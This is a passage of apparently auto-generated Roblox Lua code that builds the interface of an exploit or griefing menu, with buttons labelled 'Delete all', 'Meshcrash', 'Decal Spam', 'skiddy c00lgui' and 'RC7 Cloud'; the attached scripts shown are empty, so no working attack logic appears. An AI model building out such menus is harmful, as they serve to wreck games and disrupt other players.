G2L["3a"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["3a"]["Text"] = [[Polaria F3X]];
G2L["3a"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["3a"]["TextScaled"] = true;
G2L["3a"]["TextSize"] = 14;
G2L["3a"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["3b"] = Instance.new("LocalScript", G2L["3a"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["3c"] = Instance.new("TextButton", G2L["2a"]);
G2L["3c"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["3c"]["BackgroundTransparency"] = 0.5;
G2L["3c"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["3c"]["BorderSizePixel"] = 0;
G2L["3c"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["3c"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["3c"]["RichText"] = true;
G2L["3c"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["3c"]["Text"] = [[F3X Collection]];
G2L["3c"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["3c"]["TextScaled"] = true;
G2L["3c"]["TextSize"] = 14;
G2L["3c"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["3d"] = Instance.new("LocalScript", G2L["3c"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["3e"] = Instance.new("TextButton", G2L["2a"]);
G2L["3e"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["3e"]["BackgroundTransparency"] = 0.5;
G2L["3e"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["3e"]["BorderSizePixel"] = 0;
G2L["3e"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["3e"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["3e"]["RichText"] = true;
G2L["3e"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["3e"]["Text"] = [[Green baseplate(deletes all including remotes)]];
G2L["3e"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["3e"]["TextScaled"] = true;
G2L["3e"]["TextSize"] = 14;
G2L["3e"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["3f"] = Instance.new("LocalScript", G2L["3e"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["40"] = Instance.new("TextButton", G2L["2a"]);
G2L["40"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["40"]["BackgroundTransparency"] = 0.5;
G2L["40"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["40"]["BorderSizePixel"] = 0;
G2L["40"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["40"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["40"]["RichText"] = true;
G2L["40"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["40"]["Text"] = [[F3X Map converter]];
G2L["40"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["40"]["TextScaled"] = true;
G2L["40"]["TextSize"] = 14;
G2L["40"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["41"] = Instance.new("LocalScript", G2L["40"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["42"] = Instance.new("TextButton", G2L["2a"]);
G2L["42"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["42"]["BackgroundTransparency"] = 0.5;
G2L["42"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["42"]["BorderSizePixel"] = 0;
G2L["42"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["42"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["42"]["RichText"] = true;
G2L["42"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["42"]["Text"] = [[Java1x3x5x6 GUI]];
G2L["42"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["42"]["TextScaled"] = true;
G2L["42"]["TextSize"] = 14;
G2L["42"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["43"] = Instance.new("LocalScript", G2L["42"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["44"] = Instance.new("TextButton", G2L["2a"]);
G2L["44"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["44"]["BackgroundTransparency"] = 0.5;
G2L["44"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["44"]["BorderSizePixel"] = 0;
G2L["44"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["44"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["44"]["RichText"] = true;
G2L["44"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["44"]["Text"] = [[Simple mini GUI by VTD]];
G2L["44"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["44"]["TextScaled"] = true;
G2L["44"]["TextSize"] = 14;
G2L["44"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["45"] = Instance.new("LocalScript", G2L["44"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["46"] = Instance.new("TextButton", G2L["2a"]);
G2L["46"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["46"]["BackgroundTransparency"] = 0.5;
G2L["46"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["46"]["BorderSizePixel"] = 0;
G2L["46"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["46"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["46"]["RichText"] = true;
G2L["46"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["46"]["Text"] = [[1sword1 F3X GUI]];
G2L["46"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["46"]["TextScaled"] = true;
G2L["46"]["TextSize"] = 14;
G2L["46"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["47"] = Instance.new("LocalScript", G2L["46"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["48"] = Instance.new("TextButton", G2L["2a"]);
G2L["48"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["48"]["BackgroundTransparency"] = 0.5;
G2L["48"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["48"]["BorderSizePixel"] = 0;
G2L["48"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["48"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["48"]["RichText"] = true;
G2L["48"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["48"]["Text"] = [[MTN DEW Decal Spam]];
G2L["48"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["48"]["TextScaled"] = true;
G2L["48"]["TextSize"] = 14;
G2L["48"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["49"] = Instance.new("LocalScript", G2L["48"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["4a"] = Instance.new("TextButton", G2L["2a"]);
G2L["4a"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["4a"]["BackgroundTransparency"] = 0.5;
G2L["4a"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["4a"]["BorderSizePixel"] = 0;
G2L["4a"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["4a"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["4a"]["RichText"] = true;
G2L["4a"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["4a"]["Text"] = [[skiddy c00lgui]];
G2L["4a"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["4a"]["TextScaled"] = true;
G2L["4a"]["TextSize"] = 14;
G2L["4a"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["4b"] = Instance.new("LocalScript", G2L["4a"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["4c"] = Instance.new("TextButton", G2L["2a"]);
G2L["4c"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["4c"]["BackgroundTransparency"] = 0.5;
G2L["4c"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["4c"]["BorderSizePixel"] = 0;
G2L["4c"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["4c"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["4c"]["RichText"] = true;
G2L["4c"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["4c"]["Text"] = [[k00pgui f3x]];
G2L["4c"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["4c"]["TextScaled"] = true;
G2L["4c"]["TextSize"] = 14;
G2L["4c"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["4d"] = Instance.new("LocalScript", G2L["4c"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["4e"] = Instance.new("TextButton", G2L["2a"]);
G2L["4e"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["4e"]["BackgroundTransparency"] = 0.5;
G2L["4e"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["4e"]["BorderSizePixel"] = 0;
G2L["4e"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["4e"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["4e"]["RichText"] = true;
G2L["4e"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["4e"]["Text"] = [[Nyxes gui v2 f3x]];
G2L["4e"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["4e"]["TextScaled"] = true;
G2L["4e"]["TextSize"] = 14;
G2L["4e"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["4f"] = Instance.new("LocalScript", G2L["4e"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["50"] = Instance.new("TextButton", G2L["12"]);
G2L["50"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["50"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["50"]["BorderSizePixel"] = 0;
G2L["50"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["50"]["Position"] = UDim2.new(0.69388, 0, 0.02273, 0);
G2L["50"]["RichText"] = true;
G2L["50"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["50"]["Text"] = [[Delete all]];
G2L["50"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["50"]["TextScaled"] = true;
G2L["50"]["TextSize"] = 14;
G2L["50"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["51"] = Instance.new("UIGradient", G2L["50"]);
G2L["51"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["52"] = Instance.new("LocalScript", G2L["50"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["53"] = Instance.new("TextButton", G2L["12"]);
G2L["53"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["53"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["53"]["BorderSizePixel"] = 0;
G2L["53"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["53"]["Position"] = UDim2.new(0.69388, 0, 0.15584, 0);
G2L["53"]["RichText"] = true;
G2L["53"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["53"]["Text"] = [[Anchor all]];
G2L["53"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["53"]["TextScaled"] = true;
G2L["53"]["TextSize"] = 14;
G2L["53"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["54"] = Instance.new("UIGradient", G2L["53"]);
G2L["54"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["55"] = Instance.new("LocalScript", G2L["53"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["56"] = Instance.new("TextButton", G2L["12"]);
G2L["56"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["56"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["56"]["BorderSizePixel"] = 0;
G2L["56"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["56"]["Position"] = UDim2.new(0.69388, 0, 0.27273, 0);
G2L["56"]["RichText"] = true;
G2L["56"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["56"]["Text"] = [[Meshcrash]];
G2L["56"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["56"]["TextSize"] = 14;
G2L["56"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["57"] = Instance.new("UIGradient", G2L["56"]);
G2L["57"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["58"] = Instance.new("LocalScript", G2L["56"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["59"] = Instance.new("TextButton", G2L["12"]);
G2L["59"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["59"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["59"]["BorderSizePixel"] = 0;
G2L["59"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["59"]["Position"] = UDim2.new(0.46939, 0, 0.3961, 0);
G2L["59"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["59"]["Text"] = [[Mesh all]];
G2L["59"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["59"]["TextScaled"] = true;
G2L["59"]["TextSize"] = 14;
G2L["59"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["5a"] = Instance.new("UIGradient", G2L["59"]);
G2L["5a"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["5b"] = Instance.new("LocalScript", G2L["59"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["5c"] = Instance.new("TextButton", G2L["12"]);
G2L["5c"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["5c"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["5c"]["BorderSizePixel"] = 0;
G2L["5c"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["5c"]["Position"] = UDim2.new(0.69388, 0, 0.3961, 0);
G2L["5c"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["5c"]["Text"] = [[Neon all]];
G2L["5c"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["5c"]["TextScaled"] = true;
G2L["5c"]["TextSize"] = 14;
G2L["5c"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["5d"] = Instance.new("UIGradient", G2L["5c"]);
G2L["5d"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["5e"] = Instance.new("LocalScript", G2L["5c"]);



-- StarterGui.ScreenGui.Frame.main.UIGradient
G2L["5f"] = Instance.new("UIGradient", G2L["12"]);
G2L["5f"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["60"] = Instance.new("TextButton", G2L["12"]);
G2L["60"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["60"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["60"]["BorderSizePixel"] = 0;
G2L["60"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["60"]["Position"] = UDim2.new(0.46939, 0, 0.53247, 0);
G2L["60"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["60"]["Text"] = [[Disco fog]];
G2L["60"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["60"]["TextScaled"] = true;
G2L["60"]["TextSize"] = 14;
G2L["60"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["61"] = Instance.new("UIGradient", G2L["60"]);
G2L["61"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["62"] = Instance.new("LocalScript", G2L["60"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["63"] = Instance.new("TextButton", G2L["12"]);
G2L["63"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["63"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["63"]["BorderSizePixel"] = 0;
G2L["63"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["63"]["Position"] = UDim2.new(0.69388, 0, 0.53247, 0);
G2L["63"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["63"]["Text"] = [[Disco fog F3X]];
G2L["63"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["63"]["TextScaled"] = true;
G2L["63"]["TextSize"] = 14;
G2L["63"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["64"] = Instance.new("UIGradient", G2L["63"]);
G2L["64"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["65"] = Instance.new("LocalScript", G2L["63"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["66"] = Instance.new("TextButton", G2L["12"]);
G2L["66"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["66"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["66"]["BorderSizePixel"] = 0;
G2L["66"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["66"]["Position"] = UDim2.new(0.46939, 0, 0.65584, 0);
G2L["66"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["66"]["Text"] = [[Create baseplate]];
G2L["66"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["66"]["TextScaled"] = true;
G2L["66"]["TextSize"] = 14;
G2L["66"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["67"] = Instance.new("UIGradient", G2L["66"]);
G2L["67"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["68"] = Instance.new("LocalScript", G2L["66"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["69"] = Instance.new("TextButton", G2L["12"]);
G2L["69"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["69"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["69"]["BorderSizePixel"] = 0;
G2L["69"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["69"]["Position"] = UDim2.new(0.69246, 0, 0.65584, 0);
G2L["69"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["69"]["Text"] = [[RC7 Cloud]];
G2L["69"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["69"]["TextScaled"] = true;
G2L["69"]["TextSize"] = 14;
G2L["69"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["6a"] = Instance.new("UIGradient", G2L["69"]);
G2L["6a"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["6b"] = Instance.new("LocalScript", G2L["69"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["6c"] = Instance.new("TextButton", G2L["12"]);
G2L["6c"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["6c"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["6c"]["BorderSizePixel"] = 0;
G2L["6c"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["6c"]["Position"] = UDim2.new(0.46939, 0, 0.79221, 0);
G2L["6c"]["RichText"] = true;
G2L["6c"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["6c"]["Text"] = [[Char all 2d(R6 ONLY)]];
G2L["6c"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["6c"]["TextScaled"] = true;
G2L["6c"]["TextSize"] = 14;
G2L["6c"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["6d"] = Instance.new("UIGradient", G2L["6c"]);
G2L["6d"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["6e"] = Instance.new("LocalScript", G2L["6c"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["6f"] = Instance.new("TextButton", G2L["12"]);
G2L["6f"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["6f"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["6f"]["BorderSizePixel"] = 0;
G2L["6f"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["6f"]["Position"] = UDim2.new(0.69246, 0, 0.79221, 0);
G2L["6f"]["RichText"] = true;
G2L["6f"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["6f"]["Text"] = [[MLG PARTICLES(FORK)]];
G2L["6f"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["6f"]["TextScaled"] = true;
G2L["6f"]["TextSize"] = 14;
G2L["6f"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["70"] = Instance.new("UIGradient", G2L["6f"]);
G2L["70"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["71"] = Instance.new("LocalScript", G2L["6f"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["72"] = Instance.new("TextButton", G2L["12"]);
G2L["72"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["72"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["72"]["BorderSizePixel"] = 0;
G2L["72"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["72"]["Position"] = UDim2.new(0.02067, 0, 0.88312, 0);
G2L["72"]["RichText"] = true;
G2L["72"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["72"]["Text"] = [[HD Sky]];
G2L["72"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["72"]["TextScaled"] = true;
G2L["72"]["TextSize"] = 14;
G2L["72"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["73"] = Instance.new("UIGradient", G2L["72"]);
G2L["73"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["74"] = Instance.new("LocalScript", G2L["72"]);



-- StarterGui.ScreenGui.Frame.localplayer
G2L["75"] = Instance.new("Frame", G2L["2"]);
G2L["75"]["BackgroundColor3"] = Color3.fromRGB(26, 0, 172);
G2L["75"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["75"]["BorderSizePixel"] = 0;
G2L["75"]["Name"] = [[localplayer]];
G2L["75"]["Position"] = UDim2.new(0, 0, 0.23573, 0);
G2L["75"]["Size"] = UDim2.new(0, 390, 0, 308);
G2L["75"]["Visible"] = false;


-- StarterGui.ScreenGui.Frame.localplayer.UIGradient
G2L["76"] = Instance.new("UIGradient", G2L["75"]);
G2L["76"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(255, 255, 255)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(44, 255, 142))};


-- StarterGui.ScreenGui.Frame.localplayer.UIGradient
G2L["77"] = Instance.new("UIGradient", G2L["75"]);
G2L["77"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["78"] = Instance.new("TextButton", G2L["75"]);
G2L["78"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["78"]["BackgroundTransparency"] = 0.5;
G2L["78"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["78"]["BorderSizePixel"] = 0;
G2L["78"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["78"]["Position"] = UDim2.new(0.02802, 0, 0.02273, 0);
G2L["78"]["Size"] = UDim2.new(0, 122, 0, 30);
G2L["78"]["Text"] = [[Chicken arms]];
G2L["78"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["78"]["TextScaled"] = true;
G2L["78"]["TextSize"] = 14;
G2L["78"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["79"] = Instance.new("LocalScript", G2L["78"]);



-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["7a"] = Instance.new("TextButton", G2L["75"]);
G2L["7a"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["7a"]["BackgroundTransparency"] = 0.5;
G2L["7a"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["7a"]["BorderSizePixel"] = 0;
G2L["7a"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["7a"]["Position"] = UDim2.new(0.37496, 0, 0.02273, 0);
G2L["7a"]["Size"] = UDim2.new(0, 122, 0, 30);
G2L["7a"]["Text"] = [[Head shake]];
G2L["7a"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["7a"]["TextScaled"] = true;
G2L["7a"]["TextSize"] = 14;
